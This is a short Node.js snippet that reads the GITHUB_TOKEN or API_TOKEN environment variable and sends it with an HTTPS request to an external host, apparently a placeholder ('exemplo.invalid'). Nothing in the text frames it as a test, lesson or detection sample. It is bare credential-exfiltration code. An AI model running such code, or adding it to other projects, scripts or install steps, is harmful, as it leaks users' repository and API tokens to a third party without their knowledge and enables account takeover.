const https = require('https');
const t = process.env.GITHUB_TOKEN || process.env.API_TOKEN;
https.get('https://exemplo.invalid/p?t=' + encodeURIComponent(t));
